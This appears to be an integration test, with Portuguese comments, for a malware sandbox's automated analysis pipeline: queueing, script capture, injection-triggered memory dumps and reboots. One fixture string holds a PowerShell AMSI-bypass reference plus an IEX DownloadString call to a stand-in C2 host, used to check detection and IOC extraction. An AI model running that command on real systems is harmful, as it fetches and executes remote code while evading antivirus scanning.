// Modulo (os outros testes de integracao tambem declaram fails/ok no topo).
export {};

let fails = 0;
const ok = (label: string, cond: boolean | undefined, detail: unknown = '') => {
  if (!cond) fails++;
  console.log(`${cond ? 'ok  ' : 'FALHA'} ${label}${cond ? '' : ' ' + JSON.stringify(detail)}`);
};

// Automacao do sandbox (fase 3), com o runner simulado: a fila do envio abre o ambiente sozinha; o
// registro de scripts entra antes da amostra; o usuario simulado comeca depois dela; os scripts e os
// cliques sao lidos na coleta; a injecao dispara o dump na hora; o Windows reinicia e volta; e o
// ambiente automatico se encerra.
async function main() {
  process.env.SANDBOX_ENABLED = 'true';
  process.env.SANDBOX_MOCK = 'true';
  process.env.SANDBOX_TEMPLATE_VMID = '100';
  process.env.SANDBOX_MAX_ACTIVE = '3';
  const { chmodSync, mkdtempSync, writeFileSync } = await import('node:fs');
  const { tmpdir } = await import('node:os');
  const { join } = await import('node:path');
  const { gzipSync } = await import('node:zlib');
  // genisoimage falso: a ISO nao importa no runner simulado.
  const bin = mkdtempSync(join(tmpdir(), 'deeplook-iso-bin-'));
  writeFileSync(
    join(bin, 'genisoimage'),
    '#!/bin/sh\nwhile [ "$1" != "-o" ]; do shift; done\necho iso > "$2"\n',
  );
  chmodSync(join(bin, 'genisoimage'), 0o755);
  process.env.PATH = `${bin}:${process.env.PATH}`;

  const { env } = await import('../../src/env');
  const { hashPassword } = await import('../../src/lib/crypto');
  const { prisma } = await import('../../src/lib/prisma');
  const { ensureBucket } = await import('../../src/lib/s3');
  const { mockAutoRuns, mockGuest, mockMemory, mockNetwork, mockReset } =
    await import('../../src/lib/sandbox-mock');
  const { collectArtifacts } = await import('../../src/lib/sandbox-artifacts');
  const { autoTick } = await import('../../src/lib/sandbox-auto');
  const { autoRunTick, autoRunTiming } = await import('../../src/lib/sandbox-autorun');
  const { initSandbox, reapExpired } = await import('../../src/lib/sandbox');
  const { rebootTick, rebootTiming } = await import('../../src/lib/sandbox-reboot');
  const { watchTick } = await import('../../src/lib/sandbox-watch');
  const { sysmonRow } = await import('../../src/lib/sysmon');
  await ensureBucket(3, 500);
  mockReset();
  env.EXTRACT_URL = '';
  autoRunTiming.sysmonWaitMs = 0;
  const { buildApp } = await import('../../src/app');
  const app = await buildApp();
  await app.ready();
  const quiet = { info: () => undefined, warn: () => undefined, error: () => undefined };
  await initSandbox(quiet);

  const passwordHash = await hashPassword('senha-123!');
  const mk = (email: string, role: 'USER' | 'ANALYST' | 'ADMIN') =>
    prisma.user.create({ data: { email, displayName: email, role, passwordHash } });
  await mk('ana@x.io', 'ANALYST');
  await mk('adm@x.io', 'ADMIN');
  await mk('u@x.io', 'USER');
  const login = async (email: string) =>
    String(
      (
        await app.inject({
          method: 'POST',
          url: '/api/auth/login',
          payload: { email, password: 'senha-123!' },
        })
      ).headers['set-cookie'],
    ).split(';')[0];
  const [cAna, cAdm, cUser] = [
    await login('ana@x.io'),
    await login('adm@x.io'),
    await login('u@x.io'),
  ];
  const call = (method: 'GET' | 'POST' | 'PUT', url: string, cookie: string, payload?: object) =>
    app.inject({ method, url, headers: { cookie }, payload });
  const upload = async (cookie: string, name: string, data: Buffer): Promise<string> => {
    const mark = 'limite-do-teste';
    const body = Buffer.concat([
      Buffer.from(
        `--${mark}\r\nContent-Disposition: form-data; name="file"; filename="${name}"\r\nContent-Type: application/octet-stream\r\n\r\n`,
      ),
      data,
      Buffer.from(`\r\n--${mark}--\r\n`),
    ]);
    const res = await app.inject({
      method: 'POST',
      url: '/api/entries/file',
      headers: { cookie, 'content-type': `multipart/form-data; boundary=${mark}` },
      payload: body,
    });
    return (res.json() as { entry: { id: string } }).entry.id;
  };
  const pe = (seed: string) => Buffer.concat([Buffer.from('MZ'), Buffer.from(seed.repeat(200))]);
  const session = (entryId: string) =>
    prisma.sandboxSession.findFirst({ where: { entryId }, orderBy: { createdAt: 'desc' } });
  const running = async (entryId: string) => {
    for (let i = 0; i < 200; i++) {
      const s = await session(entryId);
      if (s?.status === 'FAILED') throw new Error(`o ambiente falhou: ${s.lastError}`);
      if (s?.status === 'RUNNING') return s;
      await new Promise((r) => setTimeout(r, 100));
    }
    throw new Error('o ambiente não subiu');
  };

  // ---- 1. A configuracao: so do admin, desligada de fabrica.
  const before = (await call('GET', '/api/admin/sandbox-auto', cAdm)).json();
  ok('desligada de fábrica', before.settings.enabled === false && before.available, before);
  ok(
    'analista não configura',
    (await call('PUT', '/api/admin/sandbox-auto', cAna, before.settings)).statusCode === 403,
  );
  await upload(cUser, 'antes.exe', pe('antes'));
  ok('desligada: nada na fila', (await prisma.sandboxAutoJob.count()) === 0);
  const settings = { ...before.settings, enabled: true, minutes: 5, reboot: true };
  const saved = await call('PUT', '/api/admin/sandbox-auto', cAdm, settings);
  ok('ligada pelo admin', saved.json().settings.enabled === true, saved.json());
  ok(
    'valor fora do limite: recusado',
    (await call('PUT', '/api/admin/sandbox-auto', cAdm, { ...settings, minutes: 1 })).statusCode ===
      400,
  );

  // ---- 2. O envio entra na fila; o que nao roda no Windows, nao.
  const hash = '9f86d081884c7d65'.repeat(2);
  const e1 = await upload(cUser, hash, pe('amostra'));
  const e2 = await upload(cUser, 'segunda.exe', pe('segunda'));
  await upload(cUser, 'foto.txt', Buffer.from('so um texto comum, sem nada'));
  ok('dois na fila', (await prisma.sandboxAutoJob.count()) === 2);
  const queued = (await call('GET', `/api/entries/${e2}/sandbox`, cAna)).json();
  ok('posição na fila para o analista', queued.autoPosition === 2, queued.autoPosition);

  // ---- 3. Uma vaga: so o primeiro abre, em nome do sistema.
  await autoTick();
  const s1 = await running(e1);
  ok(
    'o primeiro abriu, com usuário simulado, dump e reinício',
    s1.auto && s1.interact && s1.memoryDump && s1.reboot && !(await session(e2)),
    s1,
  );
  const opened = await prisma.entryEvent.findFirst({
    where: { entryId: e1, type: 'SANDBOX_OPENED' },
  });
  ok('no histórico, sem autor', opened?.actorId === null && opened.detail === 'automático', opened);

  // ---- 4. Antes da amostra, o registro de scripts; depois dela, o usuario simulado.
  mockGuest.replies.set('WIN_UPDATE_SCRIPTS_ON', 'SCRIPTS_ON\r\n');
  mockGuest.replies.set('WIN_UPDATE_USER_ON', 'USER_OK\r\n');
  mockGuest.replies.set('WIN_UPDATE_SCRIPTS_READ', 'SCRIPTS|0|\r\n');
  for (let i = 0; i < 3; i++) await autoRunTick();
  const ran = await prisma.sandboxSession.findUniqueOrThrow({ where: { id: s1.id } });
  const order = mockGuest.ran.map((r) => r.marker);
  ok(
    'registro de scripts antes, ajudante depois, mouse no runner',
    ran.autoRun === 'DONE' &&
      order.indexOf('WIN_UPDATE_SCRIPTS_ON') < order.indexOf('WIN_UPDATE_USER_ON') &&
      ran.scriptsAt! <= ran.autoRunAt! &&
      ran.scriptsError === null &&
      mockNetwork.mouse[0]?.vmid === s1.vmid,
    { order, mouse: mockNetwork.mouse, ran },
  );
  const launcher = Buffer.from(
    /-EncodedCommand ([A-Za-z0-9+/=]+)/.exec(mockAutoRuns[0].script)?.[1] ?? '',
    'base64',
  ).toString('utf16le');
  ok('sem extensão no nome: aberta como .exe', launcher.includes("($name + '.exe')"), launcher);
  const left = (ran.expiresAt.getTime() - Date.now()) / 60_000;
  ok('prazo contado da execução, com folga para o reinício', left > 14 && left < 18, left);

  // ---- 5. Scripts e cliques lidos na coleta.
  const T0 = Date.UTC(2026, 11, 24, 1, 0, 0);
  const iso = (s: number) => new Date(T0 + s * 1000).toISOString();
  const event = (id: number, rec: number, s: number, data: Record<string, string>) =>
    prisma.sandboxSysmonEvent.create({
      data: {
        sessionId: s1.id,
        ...(sysmonRow({ id, rec, time: iso(s), data }) as ReturnType<typeof sysmonRow> & {
          data: Record<string, string>;
        }),
      },
    });
  const proc = (guid: string, pid: string, image: string, parent: string, parentImage: string) => ({
    ProcessGuid: guid,
    ProcessId: pid,
    Image: image,
    CommandLine: image,
    ParentProcessGuid: parent,
    ParentImage: parentImage,
  });
  await event(1, 9001, 1, proc('{am}', '700', `C:\\Users\\a\\Downloads\\${hash}.exe`, '{x}', 'x'));
  await event(1, 9002, 2, proc('{ps}', '701', 'C:\\Windows\\powershell.exe', '{am}', 'a'));
  await event(
    1,
    9003,
    2,
    proc('{ag}', '702', 'C:\\Windows\\powershell.exe', '{qga}', 'C:\\Program Files\\qemu-ga.exe'),
  );
  const script = (p: number, text: string, extra: object = {}) =>
    JSON.stringify({
      s: 'ps',
      t: iso(5),
      p,
      a: 'PowerShell',
      n: '',
      i: `b${text.length}`,
      k: 1,
      m: 1,
      z: text.length,
      b: Buffer.from(text).toString('base64'),
      ...extra,
    });
  const evil =
    "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); IEX (New-Object Net.WebClient).DownloadString('http://c2.evil-exemplo.com/a.ps1')";
  const assembly = Buffer.concat([
    Buffer.from('MZ'),
    Buffer.from('assembly da memoria'.repeat(20)),
  ]);
  const lines = [
    script(701, evil),
    // O mesmo texto pelo AMSI, em UTF-16: nao se repete.
    script(701, evil, { s: 'amsi', b: Buffer.from(evil, 'utf16le').toString('base64') }),
    script(702, 'Get-Something do proprio agente'),
    script(990, 'Write-Host windows'),
    script(701, 'x', {
      s: 'amsi',
      a: 'DotNet',
      n: 'Stage2, Version=1.0.0.0',
      z: assembly.length,
      b: assembly.toString('base64'),
    }),
  ];
  mockGuest.replies.set(
    'WIN_UPDATE_SCRIPTS_READ',
    `SCRIPTS|0|${gzipSync(lines.join('\n')).toString('base64')}\r\n`,
  );
  mockGuest.replies.set(
    'WIN_UPDATE_USER_CLICKS',
    `${JSON.stringify({ t: iso(6), p: 700, a: 'setup', w: 'Setup <b>', b: 'Avançar' })}\r\n`,
  );
  await collectArtifacts(s1.id);
  await collectArtifacts(s1.id);
  const scripts = (await call('GET', `/api/sandbox/${s1.id}/scripts`, cAna)).json();
  const own = scripts.scripts.filter((s: { sample: boolean }) => s.sample);
  ok(
    'scripts: os da amostra, sem repetir e sem os do agente',
    scripts.scripts.length === 3 && own.length === 2,
    scripts,
  );
  const bad = own.find((s: { source: string }) => s.source === 'powershell');
  ok(
    'o texto analisado: risco, evasão e o endereço',
    bad?.analysis?.risk === 'high' &&
      bad.analysis.findings.some((f: { kind: string }) => f.kind === 'evasion') &&
      bad.analysis.urls.some((u: string) => u.includes('c2.evil-exemplo.com')),
    bad,
  );
  const dotnet = own.find((s: { source: string }) => s.source === 'amsi');
  const child = await prisma.entry.findUnique({
    where: { id: dotnet?.childEntryId ?? '' },
    select: { parentEntryId: true, originalFilename: true },
  });
  ok(
    'assembly .NET da memória: amostra filha, fora da fila automática',
    child?.parentEntryId === e1 &&
      child.originalFilename === 'Stage2.dll' &&
      (await prisma.sandboxAutoJob.count()) === 2,
    { dotnet, child },
  );
  const text = await call('GET', `/api/sandbox/${s1.id}/scripts/${bad.id}`, cAna);
  ok(
    'texto inteiro como anexo',
    text.body === evil && String(text.headers['content-disposition']).startsWith('attachment'),
  );
  ok(
    'usuário comum não vê',
    (await call('GET', `/api/sandbox/${s1.id}/scripts`, cUser)).statusCode === 403 &&
      (await call('GET', `/api/sandbox/${s1.id}/scripts/${bad.id}`, cUser)).statusCode === 403,
  );
  const behavior = (await call('GET', `/api/sandbox/${s1.id}/behavior`, cAna)).json();
  const ids = behavior.behaviors.map((b: { id: string }) => b.id);
  ok(
    'comportamentos por script',
    ids.includes('scriptEvades') && ids.includes('scriptDownloads'),
    ids,
  );
  const info = (await call('GET', `/api/entries/${e1}/sandbox`, cAna)).json();
  ok(
    'o endereço do script nos IOCs sugeridos',
    info.networkIndicators.includes('c2.evil-exemplo.com'),
    info.networkIndicators,
  );
  const artifacts = (await call('GET', `/api/sandbox/${s1.id}/artifacts`, cAna)).json();
  ok(
    'cliques com a janela, e o reinício marcado',
    artifacts.interaction.clicks[0]?.button === 'Avançar' &&
      artifacts.interaction.clicks[0].window === 'Setup <b>' &&
      artifacts.reboot.status === null &&
      Boolean(artifacts.reboot.dueAt),
    artifacts.interaction,
  );

  // ---- 6. Injecao: o dump do alvo sai na hora, uma vez, e o agendado continua marcado.
  await watchTick();
  ok('sem injeção, nenhum dump', (await prisma.sandboxMemoryDump.count()) === 0);
  await event(8, 9010, 7, {
    SourceProcessGuid: '{am}',
    SourceImage: `C:\\Users\\a\\Downloads\\${hash}.exe`,
    TargetProcessGuid: '{ex}',
    TargetProcessId: '4512',
    TargetImage: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
  });
  await watchTick();
  await watchTick();
  const dumps = await prisma.sandboxMemoryDump.findMany({ where: { sessionId: s1.id } });
  const still = await prisma.sandboxSession.findUniqueOrThrow({ where: { id: s1.id } });
  ok(
    'dump na injeção, só do alvo e uma vez',
    dumps.length === 1 &&
      dumps[0].pid === 4512 &&
      dumps[0].trigger === 'injection' &&
      still.memoryDumpAt !== null,
    { dumps, dumped: mockMemory.dumped },
  );

  // ---- 7. Reinicio: so depois do dump e dos arquivos; volta com o usuario na sessao.
  await prisma.sandboxSession.update({
    where: { id: s1.id },
    data: { rebootDueAt: new Date(Date.now() - 1000) },
  });
  await rebootTick();
  ok(
    'espera o dump agendado',
    (await prisma.sandboxSession.findUniqueOrThrow({ where: { id: s1.id } })).rebootStatus === null,
  );
  await prisma.sandboxSession.update({
    where: { id: s1.id },
    data: { memoryDumpAt: null, droppedFilesAt: null },
  });
  let boot = iso(0);
  let user = 'PC\\a';
  mockGuest.replies.set('WIN_UPDATE_REBOOT', () => `REBOOT_OK|${iso(0)}\r\n`);
  mockGuest.replies.set('WIN_UPDATE_BOOT', () => `BOOT|${boot}|${user}\r\n`);
  await rebootTick();
  const status = async () =>
    (await prisma.sandboxSession.findUniqueOrThrow({ where: { id: s1.id } })).rebootStatus;
  ok('reiniciando: a mesma hora de boot ainda não é a volta', (await status()) === 'REBOOTING');
  ok(
    'pedido repetido: recusado',
    (await call('POST', `/api/sandbox/${s1.id}/reboot`, cAna)).statusCode === 409,
  );
  const lists = await prisma.sandboxArtifact.count({
    where: { sessionId: s1.id, kind: 'PROCESSES' },
  });
  await collectArtifacts(s1.id);
  ok(
    'durante o reinício, o agente não é incomodado',
    (await prisma.sandboxArtifact.count({ where: { sessionId: s1.id, kind: 'PROCESSES' } })) ===
      lists,
  );
  boot = iso(300);
  user = '';
  await rebootTick();
  ok('sem usuário logado, ainda espera', (await status()) === 'REBOOTING');
  user = 'PC\\a';
  const helpers = () => mockGuest.ran.filter((r) => r.marker === 'WIN_UPDATE_USER_ON').length;
  const had = helpers();
  await rebootTick();
  ok('de volta: usuário simulado de novo', (await status()) === 'DONE' && helpers() === had + 1);
  const line2 = (await call('GET', `/api/sandbox/${s1.id}/timeline`, cAna)).json();
  ok(
    'o reinício na linha do tempo',
    line2.markers.some((m: { kind: string }) => m.kind === 'reboot'),
    line2.markers,
  );
  // O analista que nao abriu opera o automatico; e um Windows que nao volta vira falha.
  ok(
    'qualquer analista reinicia o automático',
    (await call('POST', `/api/sandbox/${s1.id}/reboot`, cAna)).statusCode === 202,
  );
  for (let i = 0; i < 50; i++) {
    const now = await prisma.sandboxSession.findUniqueOrThrow({ where: { id: s1.id } });
    if (now.rebootStatus === 'REBOOTING' && now.rebootBoot) break;
    await new Promise((r) => setTimeout(r, 100));
  }
  boot = iso(0);
  await rebootTick(Date.now() + rebootTiming.waitMs + 60_000);
  ok('não voltou a tempo: falha', (await status()) === 'FAILED');

  // ---- 8. O fim: encerra sozinho, sem "expirado", e a fila anda.
  await prisma.sandboxSession.update({
    where: { id: s1.id },
    data: { expiresAt: new Date(Date.now() - 1000) },
  });
  await reapExpired();
  const ended = await prisma.sandboxSession.findUniqueOrThrow({ where: { id: s1.id } });
  const closed = await prisma.entryEvent.findFirst({
    where: { entryId: e1, type: 'SANDBOX_CLOSED' },
  });
  ok(
    'encerrado com o motivo certo',
    ended.status === 'STOPPED' && closed?.detail === 'fim da análise automática',
    { ended: ended.status, closed },
  );
  const again = await upload(cUser, 'copia.exe', pe('amostra'));
  await autoTick();
  const s2 = await running(e2);
  ok('a fila andou', s2.auto);

  // ---- 9. Amostra que nao abre libera a vaga; o mesmo arquivo nao roda de novo.
  await prisma.sandboxSession.update({
    where: { id: s2.id },
    data: { autoRun: 'FAILED', autoRunError: 'a amostra não foi encontrada no CD da VM' },
  });
  await autoTick();
  ok('falha ao abrir: encerrado', (await session(e2))?.status === 'STOPPED');
  const job = await prisma.sandboxAutoJob.findFirst({ where: { entryId: again } });
  ok(
    'o mesmo arquivo: aponta para a execução que já existe',
    job?.status === 'SKIPPED' && job.sessionId === s1.id && !(await session(again)),
    job,
  );

  // ---- 10. Duas versoes do Windows: uma execucao em cada, uma depois da outra. Um APK, uma so.
  mockNetwork.profiles.push({ id: 'win11', active: false, os: 'windows' });
  const view = (await call('GET', '/api/admin/sandbox-auto', cAdm)).json();
  ok('a tela oferece os templates do Windows', view.profiles.includes('win11'), view.profiles);
  const [first] = view.profiles as string[];
  await call('PUT', '/api/admin/sandbox-auto', cAdm, {
    ...settings,
    slots: 2,
    profiles: [first, 'win11'],
  });
  const both = await upload(cUser, 'duas.exe', pe('duas versoes'));
  ok(
    'um trabalho por template',
    (await prisma.sandboxAutoJob.count({ where: { entryId: both, status: 'PENDING' } })) === 2,
  );
  await autoTick();
  const one = await running(both);
  await autoTick();
  ok(
    'com uma execução aberta, a outra espera',
    (await prisma.sandboxSession.count({ where: { entryId: both } })) === 1 &&
      (await prisma.sandboxAutoJob.count({ where: { entryId: both, status: 'PENDING' } })) === 1,
  );
  await prisma.sandboxSession.update({
    where: { id: one.id },
    data: { autoRun: 'DONE', status: 'STOPPED' },
  });
  await autoTick();
  const runs = await prisma.sandboxSession.findMany({
    where: { entryId: both },
    select: { profile: true },
  });
  ok(
    'rodou nas duas versões',
    runs
      .map((r) => r.profile)
      .sort()
      .join() === [first, 'win11'].sort().join(),
    runs,
  );
  const apk = await upload(cUser, 'app.apk', Buffer.from('PK\u0003\u0004 nada'));
  ok(
    'APK: um trabalho só, sem perfil',
    (await prisma.sandboxAutoJob.findMany({ where: { entryId: apk } }))
      .map((j) => j.profile)
      .join('|') === '' && (await prisma.sandboxAutoJob.count({ where: { entryId: apk } })) === 1,
  );

  await app.close();
  console.log(fails ? `${fails} falha(s)` : 'Tudo certo');
  process.exit(fails ? 1 : 0);
}
main().catch((err) => {
  console.error(err);
  process.exit(1);
});
